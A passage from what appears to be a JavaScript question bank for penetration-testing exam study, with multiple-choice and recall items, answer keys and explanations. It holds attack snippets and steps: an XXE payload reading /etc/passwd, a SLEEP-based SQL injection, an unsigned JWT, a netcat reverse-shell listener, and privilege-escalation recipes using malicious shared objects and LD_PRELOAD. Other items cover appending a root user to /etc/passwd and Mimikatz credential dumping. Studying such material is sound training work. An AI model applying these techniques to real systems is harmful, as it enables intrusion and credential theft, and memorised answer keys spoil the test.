      explanation: "Linux `cap_setuid+ep` capability on an interpreter allows the binary to set its UID to `0` (root) and launch a root shell."
    },
    {
      id: "pen-74",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows enumeration tool is the Windows counterpart to LinPEAS, automatically auditing services, registry keys, scheduled tasks, tokens, and unquoted paths for privilege escalation?",
      options: [
        "WinPEAS",
        "Responder",
        "Gobuster",
        "Kismet"
      ],
      answerIndex: 0,
      explanation: "WinPEAS checks Windows hosts for misconfigured service permissions, `AlwaysInstallElevated`, `SeImpersonatePrivilege`, and stored credentials."
    },
    {
      id: "pen-75",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the `john` (John the Ripper) command below. What does `--wordlist=rockyou.txt` instruct John to perform?",
      snippet: `john --wordlist=/usr/share/wordlists/rockyou.txt shadow_hashes.txt`,
      options: [
        "Dictionary-Based Offline Password Cracking Against Extracted Hashes",
        "Online SSH Brute-Forcing Over Port 22",
        "Wireless Access Point Beacon Flooding",
        "Passive Subdomain Enumeration"
      ],
      answerIndex: 0,
      explanation: "John the Ripper tests candidate passwords from a wordlist against extracted password hashes offline."
    },
    {
      id: "pen-76",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which mobile security testing technique uses a framework like Frida or Objection at runtime to hook functions and bypass SSL certificate pinning inside an iOS or Android app?",
      options: [
        "Dynamic Instrumentation / Runtime Hooking",
        "Static Barcode Scanning",
        "ARP Cache Poisoning",
        "BGP Route Flap"
      ],
      answerIndex: 0,
      explanation: "Frida injects JavaScript hooks into running mobile processes so testers can inspect encrypted API traffic in Burp Suite."
    },
    {
      id: "pen-77",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which penetration testing engagement type provides the tester with internal architecture diagrams, source code, and valid low-privileged user credentials prior to testing?",
      options: [
        "Known Environment (White Box)",
        "Unknown Environment (Black Box)",
        "Blind Red Team Drop",
        "Passive OSINT Only"
      ],
      answerIndex: 0,
      explanation: "Known-environment (white-box) testing maximizes vulnerability coverage within a limited time window by giving full internal visibility."
    },
    {
      id: "pen-78",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Which section of a penetration test report is written specifically for C-level executives and board members, summarizing overall risk posture, key themes, and strategic priorities without low-level exploit payloads?",
      options: [
        "Executive Summary",
        "Technical Appendix / Raw Nmap XML",
        "Exploit Proof-of-Concept Shellcode Log",
        "Wordlist Dictionary Reference"
      ],
      answerIndex: 0,
      explanation: "The Executive Summary communicates business risk, root causes, and high-level remediation priorities to non-technical decision-makers."
    },
                                                                  {
      id: "pen-79",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a UDP port scan (often combined with `--top-ports 20` to enumerate DNS, SNMP, and TFTP):",
      answers: ["-sU"],
      explanation: "`-sU` sends UDP probes to identify open UDP services like SNMP (161), DNS (53), and TFTP (69)."
    },
    {
      id: "pen-80",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default UDP port number used by SNMP (Simple Network Management Protocol), frequently probed with `onesixtyone` or `snmpwalk`:",
      answers: ["161"],
      explanation: "UDP port 161 is the standard SNMP agent port where default community strings like `public` or `private` expose system data."
    },
    {
      id: "pen-81",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the `snmpwalk` command below. What is the tester attempting to do?",
      snippet: `snmpwalk -v2c -c public 10.10.20.40`,
      options: [
        "Query the SNMP MIB tree using the default 'public' community string to enumerate running processes, users, and network interfaces",
        "Brute-force SSH root passwords",
        "Capture WPA2 wireless handshakes",
        "Perform an SQL UNION injection"
      ],
      answerIndex: 0,
      explanation: "`snmpwalk` enumerates the entire SNMP Management Information Base (MIB) when default or weak community strings are left enabled."
    },
    {
      id: "pen-82",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the `dig` command below. What vulnerability is the pentester testing against `ns1.target.local`?",
      snippet: `dig axfr @ns1.target.local target.local`,
      options: [
        "Unauthenticated DNS Zone Transfer (AXFR)",
        "SMTP Open Relay",
        "LDAP Null Bind",
        "HTTP Request Smuggling"
      ],
      answerIndex: 0,
      explanation: "An `AXFR` query requests the entire DNS zone file; if unrestricted, it exposes every internal hostname and IP address."
    },
    {
      id: "pen-83",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack targets service accounts that have a Service Principal Name (SPN) set, allowing any authenticated domain user to request a TGS ticket and crack its password hash offline?",
      options: [
        "Kerberoasting",
        "AS-REP Roasting",
        "Pass-the-Hash",
        "DNS Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Kerberoasting (`GetUserSPNs.py` or Rubeus) requests RC4-encrypted TGS tickets for SPN accounts so their service passwords can be cracked offline."
    },
    {
      id: "pen-84",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which tool listens on a local network segment and poisons LLMNR, NBT-NS, and mDNS name resolution broadcasts to capture NTLMv2 password hashes from Windows hosts?",
      options: [
        "Responder",
        "Gobuster",
        "Nikto",
        "Wpscan"
      ],
      answerIndex: 0,
      explanation: "Responder answers multicast/broadcast name resolution queries when DNS fails, tricking Windows clients into sending NTLMv2 authentication hashes."
    },
    {
      id: "pen-85",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application fetches a remote URL supplied by a user without validation, allowing an attacker to reach internal services like `http://169.254.169`?",
      options: [
        "Server-Side Request Forgery (SSRF)",
        "Cross-Site Request Forgery (CSRF)",
        "DOM-Based XSS",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "SSRF forces the backend server to make HTTP requests to internal-only endpoints or cloud instance metadata services."
    },
    {
      id: "pen-86",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the XML payload below sent to a vulnerable SOAP/XML endpoint. What attack is the tester performing?",
      snippet: `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><user>&xxe;</user>`,
      options: [
        "XML External Entity (XXE) Injection",
        "SQL Boolean-Based Blind Injection",
        "Command Injection via Pipe",
        "JWT None-Algorithm Bypass"
      ],
      answerIndex: 0,
      explanation: "XXE defines an external `SYSTEM` entity pointing to local files (`file:///etc/passwd`) when XML parsers allow DTD resolution."
    },
    {
      id: "pen-87",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "A tester logs in as `userA` (`id=1042`), changes the URL parameter to `GET /api/invoices/1043`, and downloads `userB`'s private PDF invoice. What vulnerability is this?",
      options: [
        "Insecure Direct Object Reference (IDOR) / Broken Object Level Authorization (BOLA)",
        "Reflected Cross-Site Scripting (XSS)",
        "HTTP Response Splitting",
        "Subdomain Takeover"
      ],
      answerIndex: 0,
      explanation: "IDOR occurs when an API exposes sequential or predictable object IDs without verifying whether the authenticated user owns the requested resource."
    },
    {
      id: "pen-88",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester checks `env` and `/etc/crontab` and sees a root cron job running `backup.sh` without a full path (`tar -czf /tmp/backup.tar.gz *`) while `/home/user` appears first in `$PATH`. What escalation technique applies?",
      options: [
        "PATH Environment Variable Hijacking",
        "Kernel Dirty Pipe Exploit",
        "SSH Agent Forwarding Abuse",
        "LD_PRELOAD Dynamic Linker Hijack"
      ],
      answerIndex: 0,
      explanation: "Placing a malicious `tar` binary in a writable directory listed earlier in `$PATH` causes root's cron script to execute the attacker's binary instead."
    },
    {
      id: "pen-89",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which post-exploitation tool is commonly run on a compromised Windows Domain Controller or workstation (via LSASS memory or NTDS.dit) to extract plaintext credentials, NTLM hashes, and Kerberos tickets?",
      options: [
        "Mimikatz",
        "Nmap",
        "Dirb",
        "Aircrack-ng"
      ],
      answerIndex: 0,
      explanation: "Mimikatz extracts credentials from Windows LSASS process memory (`sekurlsa::logonpasswords`) and DCSync (`lsadump::dcsync`)."
    },
    {
      id: "pen-90",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the `netcat` (`nc`) command below. What role is this command performing during an engagement?",
      snippet: `nc -lvnp 4444`,
      options: [
        "Starting a local listener on TCP port 4444 to catch an incoming reverse shell",
        "Scanning all 65,535 UDP ports on a remote subnet",
        "Cracking MD5 hashes with GPU acceleration",
        "Brute-forcing HTTP Basic Auth credentials"
      ],
      answerIndex: 0,
      explanation: "`-lvnp 4444` puts Netcat into verbose listen mode without DNS lookup on port 4444 to catch reverse shell connections."
    },
    {
      id: "pen-91",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless attack sends forged IEEE 802.11 management frames to disconnect a client from an access point so the tester can capture the WPA2 4-way handshake when the client automatically reconnects?",
      options: [
        "Deauthentication Attack (`aireplay-ng --deauth`)",
        "WPS Offline PIN Hash Attack",
        "NFC Skimming",
        "Evil Twin DNS Spoofing"
      ],
      answerIndex: 0,
      explanation: "Because standard WPA2 management frames are unencrypted (without 802.11w PMF), spoofed deauth frames force clients to re-authenticate."
    },
    {
      id: "pen-92",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which document defines the authorized IP ranges, testing hours, allowed/prohibited techniques (such as DoS or social engineering), and emergency escalation contacts before testing begins?",
      options: [
        "Rules of Engagement (RoE)",
        "Non-Disclosure Agreement (NDA)",
        "Certificate Signing Request (CSR)",
        "Service Level Agreement (SLA)"
      ],
      answerIndex: 0,
      explanation: "The Rules of Engagement (RoE) establishes strict technical boundaries, scope limits, and emergency contacts for the assessment."
    },
    {
      id: "pen-93",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "During post-engagement cleanup, a tester created a temporary local administrator account (`pentest_admin`) to verify persistence on a client server. What must happen before closing the engagement?",
      options: [
        "Delete the `pentest_admin` account, verify its removal, and document the cleanup action in the final report",
        "Change its password and keep it for future engagements",
        "Leave it active so the client's blue team can find it later",
        "Disable Windows Event Logging on the server"
      ],
      answerIndex: 0,
      explanation: "Every test account, scheduled task, binary, or web shell created during testing must be removed and verified clean before closeout."
    },
                                                                   {
      id: "pen-94",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by RDP (Remote Desktop Protocol), often enumerated for BlueKeep or NLA status:",
      answers: ["3389"],
      explanation: "TCP 3389 is the default RDP port targeted for credential brute-forcing, session hijacking, and BlueKeep checks."
    },
    {
      id: "pen-95",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by LDAP (Lightweight Directory Access Protocol) for unencrypted Active Directory queries:",
      answers: ["389"],
      explanation: "TCP 389 is standard LDAP (636 is LDAPS), frequently queried for anonymous binds and domain object enumeration."
    },
    {
      id: "pen-96",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the `curl` command below. What reconnaissance task is the tester performing?",
      snippet: `curl -I -s https://example.com`,
      options: [
        "Fetching only the HTTP response headers to fingerprint server software, cookies, and security headers",
        "Uploading a PHP reverse shell via HTTP PUT",
        "Running a full SQL injection database dump",
        "Performing an SYN flood denial-of-service attack"
      ],
      answerIndex: 0,
      explanation: "`curl -I` sends an HTTP `HEAD` request to inspect `Server`, `X-Powered-By`, and `Strict-Transport-Security` headers quietly."
    },
    {
      id: "pen-97",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which tool automates passive subdomain discovery by querying certificate transparency logs, search engines, and passive DNS sources without directly scanning the target?",
      options: [
        "Amass / Subfinder",
        "Hydra",
        "Responder",
        "John the Ripper"
      ],
      answerIndex: 0,
      explanation: "Subfinder and Amass in passive mode aggregate certificate transparency and OSINT sources to map an organization's external subdomains."
    },
    {
      id: "pen-98",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack uses the Directory Replication Service Remote Protocol (`MS-DRSR`) from an account with `DS-Replication-Get-Changes-All` rights to pull password hashes from a Domain Controller without touching `NTDS.dit` on disk?",
      options: [
        "DCSync Attack (`secretsdump.py` / Mimikatz `lsadump::dcsync`)",
        "LLMNR Broadcast Poisoning",
        "ARP Cache Poisoning",
        "SMTP User Enumeration"
      ],
      answerIndex: 0,
      explanation: "DCSync impersonates a Domain Controller requesting replication updates to extract NTLM hashes and Kerberos keys remotely."
    },
    {
      id: "pen-99",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "A tester extracts the `krbtgt` account's NTLM/AES hash from a compromised Domain Controller and forges a forged TGT with a 10-year lifetime for any user. What is this persistence technique?",
      options: [
        "Golden Ticket",
        "Silver Ticket",
        "AS-REP Roasting",
        "Pass-the-Certificate"
      ],
      answerIndex: 0,
      explanation: "A Golden Ticket is signed with the `krbtgt` hash, allowing an attacker to forge valid Ticket Granting Tickets for any domain privilege."
    },
    {
      id: "pen-100",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which Cross-Site Scripting (XSS) variant occurs when malicious JavaScript is permanently saved in a database (such as a forum post or user profile bio) and executes in every visitor's browser?",
      options: [
        "Stored (Persistent) XSS",
        "Reflected XSS",
        "Blind SQL Injection",
        "Server-Side Request Forgery"
      ],
      answerIndex: 0,
      explanation: "Stored XSS persists inside backend application storage and fires automatically whenever victims load the affected page."
    },
    {
      id: "pen-101",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the URL parameter below. Which vulnerability is the tester testing when the web server pauses for exactly 10 seconds before returning an HTTP 200 response?",
      snippet: `https://example.com' AND SLEEP(10)-- -`,
      options: [
        "Time-Based Blind SQL Injection",
        "Reflected Cross-Site Scripting",
        "Cross-Site Request Forgery",
        "Directory Traversal"
      ],
      answerIndex: 0,
      explanation: "When an app suppresses database errors and shows no content difference, `SLEEP()` delays confirm blind SQL injection via response timing."
    },
    {
      id: "pen-102",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux box, a tester finds a binary `/opt/custom_app` that loads a shared library from a writable directory `/opt/lib/` (`RPATH` or `LD_LIBRARY_PATH`). How does the tester escalate privileges when root runs `/opt/custom_app`?",
      options: [
        "Compile a malicious `.so` shared object with a constructor calling `setuid(0)` and `system(\"/bin/bash\")` inside `/opt/lib/`",
        "Run `arp -a` to inspect the ARP cache",
        "Change `/etc/hostname`",
        "Flush `iptables` firewall rules"
      ],
      answerIndex: 0,
      explanation: "Shared Object (`.so`) hijacking forces a privileged executable to load attacker-controlled library code at startup."
    },
    {
      id: "pen-103",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows scheduled task or binary hijacking technique places a malicious DLL inside an application's installation folder because Windows searches the application directory before `C:\\Windows\\System32`?",
      options: [
        "DLL Search Order Hijacking",
        "Kerberoasting",
        "DNS Zone Transfer",
        "SMB Signing Downgrade"
      ],
      answerIndex: 0,
      explanation: "If a privileged binary loads a missing DLL from its own writable folder before checking `System32`, Windows executes the attacker's DLL."
    },
    {
      id: "pen-104",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the `tcpdump` command below. What is the pentester capturing?",
      snippet: `tcpdump -i eth0 -w capture.pcap port 21 or port 80`,
      options: [
        "Saving cleartext FTP (21) and HTTP (80) packets on `eth0` to `capture.pcap` to sniff credentials",
        "Brute-forcing WPA2 wireless handshakes",
        "Scanning for open UDP SNMP ports",
        "Dumping Windows LSASS memory"
      ],
      answerIndex: 0,
      explanation: "`tcpdump -w` captures raw network frames matching BPF filters (ports 21 and 80) for credential extraction in Wireshark."
    },
    {
      id: "pen-105",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless tool suite includes `airmon-ng`, `airodump-ng`, `aireplay-ng`, and `aircrack-ng` for putting Wi-Fi adapters into monitor mode, capturing handshakes, and cracking pre-shared keys?",
      options: [
        "Aircrack-ng Suite",
        "Impacket",
        "BloodHound",
        "Sqlmap"
      ],
      answerIndex: 0,
      explanation: "The Aircrack-ng suite handles end-to-end Wi-Fi assessment tasks from monitor mode (`airmon-ng`) to WPA2 PSK cracking."
    },
    {
      id: "pen-106",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "After exploiting an SSRF vulnerability on an AWS EC2 instance, which link-local IP address does a pentester query to retrieve temporary IAM role credentials?",
      options: [
        "169.254.169.254",
        "127.0.0.53",
        "192.168.1.1",
        "8.8.8.8"
      ],
      answerIndex: 0,
      explanation: "`169.254.169.254` is the cloud Instance Metadata Service (IMDS) IP used on AWS, Azure, and GCP to expose instance IAM tokens."
    },
    {
      id: "pen-107",
      domain: "Engagement Management",
      type: "mc",
      prompt: "During a physical penetration test, a tester follows an authorized employee through a badge-controlled door without scanning their own badge. What physical social engineering technique is this?",
      options: [
        "Tailgating / Piggybacking",
        "Shoulder Surfing",
        "Dumpster Diving",
        "RFID Skimming"
      ],
      answerIndex: 0,
      explanation: "Tailgating/piggybacking bypasses physical badge access controls by closely following an authorized person through a secure entrance."
    },
    {
      id: "pen-108",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why does a penetration test report use CVSS v3.1/v4.0 metrics alongside contextual environmental adjustments?",
      options: [
        "To provide a standardized, reproducible baseline severity score while reflecting the client's actual compensating controls and asset criticality",
        "To guarantee zero vulnerabilities will ever be found again",
        "To replace all remediation recommendations",
        "To encrypt the PDF report password"
      ],
      answerIndex: 0,
      explanation: "Standardized CVSS scoring paired with business context ensures findings are rated consistently and prioritized accurately."
    },
                                                                   {
      id: "pen-109",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by SSH (Secure Shell):",
      answers: ["22"],
      explanation: "TCP port 22 is the standard SSH port used for remote administration and key authentication."
    },
    {
      id: "pen-110",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to run default NSE enumeration scripts (-sC):",
      answers: ["-sC"],
      explanation: "-sC runs Nmap default scripts to enumerate SMB shares, HTTP titles, and SSL certs."
    },
    {
      id: "pen-111",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the whatweb command below. What reconnaissance task is the tester performing?",
      snippet: "whatweb -a 3 https://example.com",
      options: [
        "Fingerprinting web technologies, CMS versions, frameworks, and backend servers",
        "Cracking NTLM password hashes with GPU rules",
        "Poisoning LLMNR broadcasts on a local VLAN",
        "Capturing WPA2 4-way handshakes"
      ],
      answerIndex: 0,
      explanation: "whatweb identifies web platforms (WordPress, Apache, Nginx, PHP) and versions to target specific exploits."
    },
    {
      id: "pen-112",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which technique uses search engine operators (filetype:pdf, site:target.com, inurl:admin) to find exposed files passively?",
      options: [
        "Google Dorking (Search Engine Hacking)",
        "Aircrack-ng",
        "Responder",
        "BloodHound"
      ],
      answerIndex: 0,
      explanation: "Google Dorking uses advanced search operators to find indexed sensitive files without touching target servers."
    },
    {
      id: "pen-113",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "A tester compromises a service account NTLM hash (MSSQLSvc/db01) and forges a TGS ticket for that single service without krbtgt. What is this?",
      options: [
        "Silver Ticket",
        "Golden Ticket",
        "AS-REP Roasting",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "A Silver Ticket is forged using a target service account password hash, granting access to that service directly."
    },
    {
      id: "pen-114",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory misconfiguration (TrustedToAuthForDelegation) lets a compromised host impersonate any user to an allowed target SPN?",
      options: [
        "Kerberos Constrained Delegation Abuse (S4U2Self / S4U2Proxy)",
        "DNS Zone Transfer",
        "SMTP Open Relay",
        "DHCP Starvation"
      ],
      answerIndex: 0,
      explanation: "S4U2Self and S4U2Proxy allow accounts with Constrained Delegation to request service tickets on behalf of any user."
    },
    {
      id: "pen-115",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "A tester changes a JWT header to alg:none and strips the signature. If the server accepts the forged admin token, what flaw exists?",
      snippet: "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ.",
      options: [
        "JWT none Algorithm Signature Verification Bypass",
        "Directory Traversal",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "When JWT libraries fail to reject alg:none, attackers can modify payload claims without a valid signature."
    },
    {
      id: "pen-116",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which vulnerability occurs when user input is embedded into a template engine (Jinja2, Twig), allowing {{7*7}} to execute server-side code?",
      options: [
        "Server-Side Template Injection (SSTI)",
        "DOM-Based XSS",
        "Clickjacking",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "SSTI evaluates attacker-supplied template syntax on the backend server, often escalating to full RCE."
    },
    {
      id: "pen-117",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Linux, sudo -l shows env_keep+=LD_PRELOAD with a NOPASSWD command. How does the tester escalate to root?",
      options: [
        "Compile a malicious .so library spawning /bin/bash and run sudo LD_PRELOAD=/tmp/shell.so <allowed_binary>",
        "Delete /var/log/syslog",
        "Run ifconfig eth0 down",
        "Flush DNS cache"
      ],
      answerIndex: 0,
      explanation: "When LD_PRELOAD is preserved by sudo, the dynamic linker loads your malicious shared object as root."
    },
    {
      id: "pen-118",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows mechanism caches the last 10 domain logon verifiers locally (SECURITY hive), crackable with Hashcat -m 2100?",
      options: [
        "MSCachev2 (Domain Cached Credentials)",
        "Linux /etc/shadow",
        "WPA2 PMKID",
        "TLS Session Tickets"
      ],
      answerIndex: 0,
      explanation: "Windows stores Domain Cached Credentials (DCC2/MSCachev2) locally for offline logins, extractable via secretsdump.py."
    },
    {
      id: "pen-119",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the chisel commands below. What is the tester building between Kali and the compromised pivot host?",
      snippet: "Kali: chisel server -p 8000 --reverse | Pivot: chisel client 10.10.14.5:8000 R:socks",
      options: [
        "A reverse SOCKS5 proxy tunnel over HTTP/WebSockets to route internal network scans through the pivot host",
        "An encrypted wireless WPA3 access point",
        "An automated SQL injection scan",
        "A DNS zone transfer listener"
      ],
      answerIndex: 0,
      explanation: "chisel tunnels a reverse SOCKS5 proxy so ProxyChains can route Kali tools into isolated internal subnets."
    },
    {
      id: "pen-120",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which Bluetooth attack uses OBEX Push to send unsolicited messages or contacts to a nearby discoverable device without pairing?",
      options: [
        "Bluejacking",
        "Bluesnarfing",
        "Evil Twin",
        "KRACK"
      ],
      answerIndex: 0,
      explanation: "Bluejacking sends unsolicited data via OBEX without reading victim data (whereas Bluesnarfing steals files)."
    },
    {
      id: "pen-121",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "In AWS, a tester holds IAM keys with iam:PassRole and ec2:RunInstances. How can they escalate privileges?",
      options: [
        "Launch a new EC2 instance with an existing AdministratorAccess IAM role attached and query IMDS for its temporary credentials",
        "Run an Nmap SYN scan against amazonaws.com",
        "Modify /etc/hosts on Kali",
        "Perform an ARP spoof against Route 53"
      ],
      answerIndex: 0,
      explanation: "Pairing iam:PassRole with ec2:RunInstances lets an attacker pass a privileged role to a new instance and extract its token."
    },
    {
      id: "pen-122",
      domain: "Engagement Management",
      type: "mc",
      prompt: "A client verbally mentions an internal IP not listed in the signed Rules of Engagement and asks you to scan it. What must you do?",
      options: [
        "Refuse to scan the IP until written scope authorization is signed by an authorized client representative",
        "Scan it immediately since the client mentioned it verbally",
        "Run an exploit against it to check ownership",
        "Add it to the report without testing"
      ],
      answerIndex: 0,
      explanation: "Never test out-of-scope IPs without a formal written RoE amendment, as the address may belong to a third party."
    },
    {
      id: "pen-123",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should a pentest report group findings by root cause alongside individual host findings?",
      options: [
        "So IT teams can deploy systemic fixes across many hosts at once instead of patching symptoms one by one",
        "To hide critical vulnerabilities from leadership",
        "To shorten the engagement timeline",
        "Because single-host findings are invalid"
      ],
      answerIndex: 0,
      explanation: "Root-cause grouping helps engineering teams remediate systemic issues across the entire environment efficiently."
    },
                                                                  {
      id: "pen-124",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by MySQL databases, often probed for anonymous access or weak root credentials:",
      answers: ["3306"],
      explanation: "TCP port 3306 is the default MySQL port targeted for authentication testing and database enumeration."
    },
    {
      id: "pen-125",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform OS fingerprinting and detection (-O):",
      answers: ["-O"],
      explanation: "-O analyzes TCP/IP stack responses to identify the target operating system and kernel version."
    },
    {
      id: "pen-126",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the sublist3r command below. What reconnaissance task is the tester performing?",
      snippet: "sublist3r -d https://example.com -o subdomains.txt",
      options: [
        "Enumerating subdomains for https://example.com using search engines and OSINT sources",
        "Cracking NTLMv2 password hashes offline",
        "Poisoning ARP caches on a switched LAN",
        "Deauthenticating WPA2 wireless clients"
      ],
      answerIndex: 0,
      explanation: "Sublist3r queries public search engines, DNSdumpster, and passive APIs to discover target subdomains."
    },
    {
      id: "pen-127",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which tool connects to an exposed NFS share (TCP 2049) to list exported directories on a Linux server?",
      snippet: "showmount -e 10.10.20.30",
      options: [
        "showmount",
        "airmon-ng",
        "hashcat",
        "responder"
      ],
      answerIndex: 0,
      explanation: "showmount -e queries the NFS mount daemon to reveal exported filesystems and allowed client IP ranges."
    },
    {
      id: "pen-128",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack relays captured NTLM authentication from one host to another host where SMB signing is disabled?",
      snippet: "impacket-ntlmrelayx -tf targets.txt -smb2support",
      options: [
        "NTLM Relay Attack",
        "DNS Zone Transfer",
        "Kerberos Golden Ticket",
        "ARP Starvation"
      ],
      answerIndex: 0,
      explanation: "ntlmrelayx forwards incoming NTLM authentication sessions to targets lacking SMB signing to dump SAM hashes or run commands."
    },
    {
      id: "pen-129",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Windows file found on domain SYSVOL shares historically stored encrypted cpassword values for Group Policy Preferences (GPP), decryptable with gpp-decrypt?",
      options: [
        "Groups.xml",
        "web.config",
        "shadow.bak",
        "id_rsa.pub"
      ],
      answerIndex: 0,
      explanation: "Legacy Group Policy Preferences stored AES-encrypted passwords inside Groups.xml on SYSVOL using a publicly documented static key."
    },
    {
      id: "pen-130",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the URL below. What vulnerability occurs when an attacker supplies an external domain in a redirect parameter and tricks users into visiting a phishing site?",
      snippet: "https://example.com",
      options: [
        "Unvalidated Open Redirect",
        "Stored Cross-Site Scripting",
        "SQL UNION Injection",
        "XML External Entity Injection"
      ],
      answerIndex: 0,
      explanation: "Open redirects trust user-controlled destination URLs without allowlist validation, aiding phishing and OAuth token theft."
    },
    {
      id: "pen-131",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which vulnerability occurs when an application deserializes untrusted serialized objects (Java, PHP, Python pickle) without validation, leading to Remote Code Execution?",
      options: [
        "Insecure Deserialization",
        "Clickjacking",
        "Cross-Site Request Forgery",
        "Directory Listing"
      ],
      answerIndex: 0,
      explanation: "Insecure deserialization lets attackers supply crafted gadget chains that execute arbitrary code when reconstructed by the server."
    },
    {
      id: "pen-132",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester finds a writable /etc/passwd file (-rw-rw-rw-). How can the tester immediately escalate to root?",
      options: [
        "Generate a password hash with openssl passwd and append a new UID 0 user line directly to /etc/passwd",
        "Run netstat -tulnp to view listening ports",
        "Flush the ARP cache with ip neigh flush all",
        "Restart the SSH service without changes"
      ],
      answerIndex: 0,
      explanation: "Linux honors password hashes placed directly in /etc/passwd when the second field contains a hash instead of x, granting instant UID 0 access."
    },
    {
      id: "pen-133",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, a tester discovers a scheduled task running every 5 minutes as SYSTEM whose binary path (C:\\Scripts\\cleanup.exe) is writable by Authenticated Users. How do they escalate?",
      options: [
        "Replace cleanup.exe with a reverse-shell executable and wait for the scheduled task to trigger as SYSTEM",
        "Run ipconfig /flushdns",
        "Delete the user desktop shortcuts",
        "Change the system timezone"
      ],
      answerIndex: 0,
      explanation: "Replacing a writable binary invoked by a SYSTEM scheduled task results in SYSTEM-level execution on the next run."
    },
    {
      id: "pen-134",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the proxychains command below. What does proxychains4 do when paired with an active SOCKS5 tunnel on port 1080?",
      snippet: "proxychains4 nmap -sT -Pn 192.168.50.10",
      options: [
        "Forces Nmap TCP connect traffic through the SOCKS5 pivot proxy so Kali can scan an internal subnet",
        "Cracks WPA2 handshakes using a GPU cluster",
        "Sniffs local Ethernet frames in promiscuous mode",
        "Generates an SSL/TLS certificate signing request"
      ],
      answerIndex: 0,
      explanation: "proxychains intercepts TCP socket calls from CLI tools and routes them through SOCKS4/SOCKS5 proxies configured in proxychains4.conf."
    },
    {
      id: "pen-135",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless attack exploits a vulnerability in the WPA2 4-way handshake by replaying message 3 to force nonce reuse and decrypt client frames?",
      options: [
        "KRACK (Key Reinstallation Attack)",
        "Bluejacking",
        "NFC Relay",
        "GPS Spoofing"
      ],
      answerIndex: 0,
      explanation: "KRACK tricks a wireless client into reinstalling an already-in-use session key and resetting packet counters."
    },
    {
      id: "pen-136",
      domain: "Cloud & Container Security",
      type: "mc",
